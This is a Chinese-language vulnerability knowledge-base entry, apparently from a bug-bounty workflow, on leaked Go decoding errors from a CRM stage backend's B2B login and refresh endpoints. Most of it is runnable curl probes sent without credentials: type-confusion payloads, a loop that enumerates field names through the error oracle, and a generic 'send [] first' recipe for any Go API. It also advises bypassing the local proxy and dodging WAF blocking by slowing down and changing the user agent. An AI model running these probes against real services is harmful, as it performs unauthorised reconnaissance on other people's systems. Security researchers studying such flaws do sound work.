# KStore CRM `/v1/users/b2b/{login,refresh}` Go `encoding/json` 原始报错回显

## 0. 一句话结论

`stage-platform-<brand>-crm.<domain>` 的 `POST /v1/users/b2b/login` 与 `POST /v1/users/b2b/refresh`
把 Go `encoding/json` 的**解码错误原文**塞进响应信封的 `error` 字段返回（HTTP 400，`errCode: BAD_REQUEST`）。
零凭据、任意一次「类型不匹配」的 body 就能换出三层内部信息：

1. **结构体名 + 字段名 + 字段类型** —
   `json: cannot unmarshal object into Go struct field B2BLoginRequest.email of type string`
2. **包名 + 结构体全名**（整包 body 传 `[]`，不需要知道任何字段） —
   `json: cannot unmarshal array into Go value of type platformExlr8.B2BLoginRequest`
3. **全字段类型矩阵**（拿候选字段名逐个 object 注入即可穷举）

由此确定后端语言（Go）、JSON 实现（标准库 encoding/json，非 Fastjson/Jackson）、
内部包命名（`platformExlr8`）与接口字段契约。用途：
① 跨主机归因（同包名 ⇒ 同一套代码库的另一环境/另一服务）；
② 精确构造后续请求参数；
③ 当字段存在性 + 类型 oracle 用。

**与同靶标另两条条目不是重复（同一路由上的三个独立缺陷）**

| 条目 | 缺陷 | 判据 |
|---|---|---|
| `kstore-crm-stage-b2b-login-missing-auth-guard`（kb#1054） | login 路由**没挂鉴权守卫** | 401 响应体从 103B `unauthenticated` 偏离成 141B `failed to login: ...` |
| `kstore-crm-b2b-refresh-route-missing-auth-guard`（kb#1019） | refresh 路由没挂守卫 | 空值 400 → 非空值 500 的分叉 |
| **本条** | **解码错误未包装，原文回显** | **400 + `json: cannot unmarshal ...`（vuln_class=info-expose）** |

三条可以在同一轮探测里一起采集，payload 互不冲突。

## 1. 前置条件

- 零账号、零 Cookie、零 Authorization、零 Bearer。
- 目标：`stage` 环境的 CRM 后端 `https://stage-platform-<brand>-crm.<domain>`；
  prod 同源为 `https://prod-platform-<brand>-crm.<domain>`（用作阴性对照）。
  Cloudflare 前置路径即可，**不必** `--resolve` 直连源站。
- **必须绕本机代理**：`curl --noproxy '*'`；python 侧 `requests.Session().trust_env=False`
  或 `urllib` + `ProxyHandler({})`。本机 mitm 代理会改写/兜底响应体 —— 这是本类目标最常见的假阴性来源。
- `Content-Type: application/json`。

## 2. 复现步骤

```bash
S=https://stage-platform-<brand>-crm.<domain>
P=https://prod-platform-<brand>-crm.<domain>
C=(-sS --noproxy '*' -H 'Content-Type: application/json')
```

### 2.0 基线（先证明路由在、handler 在跑，排除兜底页）

```bash
# a) 类型正确的合法体 → 业务层错误（不是解码错误）
curl "${C[@]}" -X POST "$S/v1/users/b2b/login" \
  --data-binary '{"email":"a@b.c","password":"x"}' -w '\n[%{http_code} %{size_download}B]\n'
#   期望 401 / 141B
#   {"error":"failed to login: Code: 530, Message: error code: 1016","errCode":"UNAUTHORIZED","requestId":"..."}

# b) 缺字段 → 字段级业务校验
curl "${C[@]}" -X POST "$S/v1/users/b2b/login" --data-binary '{}' -w '\n[%{http_code} %{size_download}B]\n'
#   期望 400 / 118B {"error":"email and password are required","errCode":"BAD_REQUEST",...}

# c) 完全空 body
curl "${C[@]}" -X POST "$S/v1/users/b2b/login" --data-binary '' -w '\n[%{http_code} %{size_download}B]\n'
#   期望 400 / 90B {"error":"EOF","errCode":"BAD_REQUEST",...}
```

这三发是**互斥对照**：证明后面的 `json: cannot unmarshal ...` 只在**类型错误**时出现，
不是随便发什么都会吐结构名。

### 2.1 结构体名 + 字段名 + 字段类型（类型混淆）

```bash
# email 位传对象
curl "${C[@]}" -X POST "$S/v1/users/b2b/login" \
  --data-binary '{"email":{"$ne":null},"password":"x"}' -w '\n[%{http_code} %{size_download}B]\n'
#   期望 400 / 174B
#   {"error":"json: cannot unmarshal object into Go struct field B2BLoginRequest.email of type string",
#    "errCode":"BAD_REQUEST","requestId":"..."}

# password 位传对象
curl "${C[@]}" -X POST "$S/v1/users/b2b/login" \
  --data-binary '{"email":"a@b.c","password":{"$ne":null}}' -w '\n[%{http_code} %{size_download}B]\n'
#   期望 400 / 177B  ... Go struct field B2BLoginRequest.password of type string
```

### 2.2 包限定结构体全名（最强的首发，零字段知识）

```bash
curl "${C[@]}" -X POST "$S/v1/users/b2b/login" --data-binary '[]' -w '\n[%{http_code} %{size_download}B]\n'
#   期望 400 / 167B
#   {"error":"json: cannot unmarshal array into Go value of type platformExlr8.B2BLoginRequest",...}
```

要点：**不需要知道任何字段名**。Go 解码器在「顶层类型不匹配」时会把
`<import path 末段>.<Struct>` 完整打出来，因此这一发对任何 Go JSON 端点都值得试
（`[]` 之外还可以试 `"x"` / `1` / `true`，不同目标类型会给出不同措辞）。

### 2.3 同子树 refresh 复用同一缺陷

```bash
curl "${C[@]}" -X POST "$S/v1/users/b2b/refresh" \
  --data-binary '{"refresh_token":{"$ne":null}}' -w '\n[%{http_code} %{size_download}B]\n'
#   期望 400 / 184B  ... Go struct field B2BRefreshRequest.refresh_token of type string

curl "${C[@]}" -X POST "$S/v1/users/b2b/refresh" --data-binary '[]' -w '\n[%{http_code} %{size_download}B]\n'
#   期望 400 / 169B  ... Go value of type platformExlr8.B2BRefreshRequest
```

两条路由共用同一个「未包装解码错误」的错误处理器 ⇒ 同包名、同结构体族
（`B2BLoginRequest` / `B2BRefreshRequest`），可以确认是同一 Go 服务的同一挂载子树。

### 2.4 阴性对照：prod 已包装（环境差异即指纹）

```bash
curl "${C[@]}" -X POST "$P/v1/users/b2b/login" \
  --data-binary '{"email":{"$ne":null},"password":"x"}' -w '\n[%{http_code} %{size_download}B]\n'
#   期望 400 / 102B {"error":"Invalid request","errCode":"BAD_REQUEST","requestId":"..."}
```

prod 把解码错误收成兜底文案 ⇒ 该原文回显是 **stage 独有**，
不是「Go 默认就这样」。这条对照同时把 `stage/prod` 的构建差异固定下来：
以后任一环境变成另一种行为，说明构建/中间件变更。

### 2.5 扩面：把报错当「字段存在性 + 类型」oracle

```bash
for f in email password userName phone storeId code token refresh_token; do
  printf '%-14s ' "$f"
  curl "${C[@]}" -X POST "$S/v1/users/b2b/login" \
    --data-binary "{\"$f\":{\"x\":1}}" -o /tmp/o.txt -w '%{http_code} %{size_download} '
  head -c 130 /tmp/o.txt; echo
done
```

判据：

- 命中真实字段 + 类型为 `string` ⇒ 400 且回显
  `cannot unmarshal object into Go struct field <Struct>.<field> of type string`
  （若字段是 `int` / `bool` / 嵌套结构体，`of type` 后跟着各自类型 —— 一次拿到精确类型）。
- 字段名不存在 ⇒ **落回业务文案**（`email and password are required` / `failed to login` 等），
  因为 Go 标准库默认忽略未知字段，不会报 `unknown field`。
- 若某天出现 `json: unknown field "xxx"` ⇒ 说明服务启用了 `DisallowUnknownFields`，
  那么未知字段本身也成了「不存在」的确定性证据（判定更硬，但也更容易触发 WAF 关注）。

字段名变体（`userName` / `emailAddress` / `refreshToken`）与大小写变体也值得各打一发：
Go 的 key 匹配对字段名大小写不敏感，但 JSON tag 决定报错里打印的字段名，
可用「回显的字段名是否变成我发的那个写法」判断是否命中 json tag。

## 3. 判据速查

| 回显 | 结论 |
|---|---|
| `400｜174B｜json: cannot unmarshal object into Go struct field B2BLoginRequest.email of type string` | **成立**：解码器错误原文直出，结构体名+字段名+类型全泄露 |
| `400｜167B｜json: cannot unmarshal array into Go value of type platformExlr8.B2BLoginRequest` | **成立（最强）**：包名+结构体全名，零字段知识 |
| `400｜184B / 169B｜...B2BRefreshRequest...` | refresh 同族同缺陷 |
| `400｜102B｜Invalid request` | 已包装 / 打到了 prod ⇒ 本环境不成立 |
| `400｜118B｜email and password are required` | 字段名不存在（或类型正确但缺其它必填） |
| `400｜90B｜EOF` | body 为空 |
| `401｜141B｜failed to login: Code: 530 ...` | 类型正确的合法体基线（handler 已执行） |
| `404｜19B｜404 page not found` | 打到了 `/v1` 之外的路径 |

## 4. 影响与边界（别超卖）

- **已证实**：零凭据可反复诱导解码错误；内部结构体名、包名 `platformExlr8`、字段名与精确 Go 类型明文回显；
  stage 独有（prod 已包装）；响应字节数稳定（含固定长度 requestId），可直接当指纹。
- **未证实 / 不构成**：未取得账号、会话、Token 或任何业务数据；不是注入、不是反序列化 RCE（标准库 encoding/json 无 gadget）；
  单独定级 low，价值在 recon、字段契约发现与跨主机归因。
- **跨主机归因用法**：把 `platformExlr8` 当搜索词，对同族/同后端主机发 `[]`，
  回显同包名的即同一套代码库 —— 可把「疑似同源」升级成「确定同源」，避免去打无关子站。

## 5. 失败时的常见原因

| 现象 | 原因 / 处置 |
|---|---|
| 所有请求都拿到同一段兜底文案 | 走了本机 mitm 代理（响应被改写）⇒ 补 `--noproxy '*'` / `trust_env=False` |
| 只有 `Invalid request`，没有 `json:` 原文 | 打到了 prod，或该环境错误处理器已统一包装 ⇒ 换 stage 主机 |
| 恒为业务文案、从不出现结构体名 | body 类型其实是对的（如把对象发给了 `map`/`interface{}` 字段），或字段名不存在 |
| `404｜19B` | 路径前缀错（`/v1` 之外才有原生 19B 404） |
| `401｜103B｜unauthenticated` | 打到了 stage 的其它受守卫路径，或 login 路由未部署 |
| 被 WAF 拦截（403 / 挑战页） | 降频、单线程、换 UA；本手法只需 4~6 发，不需要扫描器 |

## 6. 一句话复用

**任何疑似 Go 后端的 JSON 接口，第一发先送 body `[]`**：
拿到 `cannot unmarshal array into Go value of type <pkg>.<Struct>` 就同时确认了
后端语言、内部包名与结构体名；再对候选字段名送 `{}`，
每命中一个就回显 `cannot unmarshal object into Go struct field <Struct>.<field> of type <T>`，
把一个黑盒接口变成带类型标注的字段清单。若只回兜底文案，说明错误处理器已包装，换 stage/预发环境再试。